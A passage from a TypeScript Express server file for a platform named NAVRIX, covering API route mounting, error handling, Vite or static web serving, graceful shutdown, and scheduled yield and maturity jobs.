app.get('/auth/callback', (req, res, next) => {
  if (req.query.code || req.query.error) {
    const query = req.url.includes('?') ? req.url.slice(req.url.indexOf('?')) : '';
    return res.redirect(`/api/v1/auth/google/callback${query}`);
  }
  next();
});

app.use('/api/portfolio', (req, res, next) => {
  req.url = `/portfolio${req.url === '/' ? '' : req.url}`;
  return router(req, res, next);
});

app.use('/api/v1', router);

// Catch unmatched /api/* routes cleanly as JSON 404
app.use('/api', (_req, res) => {
  return sendError(res, 'API_ROUTE_NOT_FOUND', 'API endpoint not found.', 404);
});

// Global API Error Handler
app.use((err: any, req: Request, res: Response, next: NextFunction) => {
  if (!req.originalUrl.startsWith('/api')) {
    return next(err);
  }
  if (err instanceof ApiError) {
    return sendError(res, err.code, err.message, err.status, err.details);
  }
  if (err instanceof VaultValidationError) {
    return sendError(res, err.code, err.message, err.statusCode, err.details);
  }
  if (err instanceof AccountDeletionHttpError) {
    return sendError(res, err.code, err.message, err.statusCode, err.details);
  }
  console.error('[NAVRIX API Error]:', err);
  return sendError(
    res,
    'INTERNAL_SERVER_ERROR',
    err?.message || 'An unexpected server error occurred.',
    500,
  );
});

// =============================================================================
// UNIFIED SINGLE-PORT SERVER BOOTSTRAP (PORT 3000 ONLY: API + WEB + ADMIN)
// =============================================================================
async function startUnifiedServer() {
  const httpServer = http.createServer(app);
  const webRoot = path.resolve(__dirname, '../../apps/web');
  const isProd = process.env.NODE_ENV === 'production';
  let viteInstance: { close?: () => Promise<void> } | null = null;

  if (!isProd && fs.existsSync(path.join(webRoot, 'index.html'))) {
    // Mount Vite dev server in middleware mode onto the SAME port 3000!
    const webRequire = createRequire(path.join(webRoot, 'package.json'));
    const viteEntryUrl = pathToFileURL(webRequire.resolve('vite')).href;
    const nativeImport = new Function('specifier', 'return import(specifier)') as (
      specifier: string,
    ) => Promise<{
      createServer: (opts: Record<string, unknown>) => Promise<{
        middlewares: express.RequestHandler;
        close: () => Promise<void>;
      }>;
    }>;
    const { createServer: createViteServer } = await nativeImport(viteEntryUrl);
    const vite = await createViteServer({
      root: webRoot,
      configFile: path.join(webRoot, 'vite.config.mjs'),
      server: {
        middlewareMode: true,
        hmr: { server: httpServer },
      },
      appType: 'spa',
    });
    viteInstance = vite;
    app.use(vite.middlewares);
  } else if (fs.existsSync(path.join(webRoot, 'dist', 'index.html'))) {
    const distDir = path.join(webRoot, 'dist');
    app.use(express.static(distDir));
    app.get(/.*/, (_req, res) => {
      res.sendFile(path.join(distDir, 'index.html'));
    });
  }

  const socketPath = process.env.UNIFIED_SOCKET;
  const shutdown = async () => {
    try {
      if (viteInstance?.close) await viteInstance.close();
    } catch {
      // ignore
    }
    httpServer.close(() => {
      if (socketPath) {
        try {
          if (fs.existsSync(socketPath)) fs.unlinkSync(socketPath);
        } catch {
          // ignore
        }
      }
      process.exit(0);
    });
  };
  process.once('SIGTERM', shutdown);
  process.once('SIGINT', shutdown);

  // Start automated Weekday-Only Yield Cron (12:00 PM IST Mon-Fri in Asia/Kolkata) + Startup Recovery
  const businessTimezone = getConfiguredBusinessTimezone();
  const schedulerCallbacks = getYieldEngineCallbacks();
  setTimeout(() => {
    backfillAndNormalizeYieldSchedules(prisma, schedulerCallbacks)
      .then(() =>
        runAutomatedYieldSweep(prisma, schedulerCallbacks, {
          triggerType: 'STARTUP_RECOVERY',
          processMaturities: () => processDueInvestmentMaturities(),
        }),
      )
      .catch(() => undefined);
    processExpiredDeletionRequests(prisma).catch(() => undefined);
  }, 5_000).unref();

  const weekdayYieldCron = cron.schedule(
    '0 12 * * 1-5',
    () => {
      runAutomatedYieldSweep(prisma, schedulerCallbacks, {
        triggerType: 'CRON_DAILY',
        processMaturities: () => processDueInvestmentMaturities(),
      }).catch(() => undefined);
    },
    { timezone: businessTimezone },
  );
  if (typeof (weekdayYieldCron as unknown as { unref?: () => void }).unref === 'function') {
    (weekdayYieldCron as unknown as { unref: () => void }).unref();
  }

  const weekendMaintenanceCron = cron.schedule(
    '5 12 * * 0,6',
    () => {
      processDueInvestmentMaturities().catch(() => undefined);
    },
    { timezone: businessTimezone },
  );
  if (typeof (weekendMaintenanceCron as unknown as { unref?: () => void }).unref === 'function') {
    (weekendMaintenanceCron as unknown as { unref: () => void }).unref();
  }

  setInterval(() => {
    runAutomatedYieldSweep(prisma, schedulerCallbacks, {
      triggerType: 'SWEEP_60S',
      processMaturities: () => processDueInvestmentMaturities(),
    }).catch(() => undefined);
    processExpiredDeletionRequests(prisma).catch(() => undefined);
  }, 60_000).unref();

  if (socketPath) {
    try {
      if (fs.existsSync(socketPath)) fs.unlinkSync(socketPath);
    } catch {
      // ignore
    }
    httpServer.listen(socketPath, () => {
      try {
        fs.chmodSync(socketPath, 0o660);
      } catch {
        // ignore
      }
      console.log(
        `\n🚀 NAVRIX Unified Platform (Web + Admin + Node.js API) live on socket ${socketPath}\n`,
      );
    });
  } else {
    httpServer.listen(PORT, '0.0.0.0', () => {
      console.log(
        `\n🚀 NAVRIX Unified Platform (Web + Admin + Node.js API) live at http://localhost:${PORT}`,
      );
      console.log(`   • Customer Web  : http://localhost:${PORT}/`);
      console.log(`   • Unified Auth  : http://localhost:${PORT}/login`);
      console.log(`   • Admin Console : http://localhost:${PORT}/admin/dashboard`);
      console.log(`   • Master Command: http://localhost:${PORT}/admin/master`);
      console.log(`   • REST API      : http://localhost:${PORT}/api/v1/health\n`);
    });
  }
}

if (require.main === module) {
  startUnifiedServer().catch((err) => {
    console.error('Failed to start unified server:', err);
    process.exit(1);
  });
}
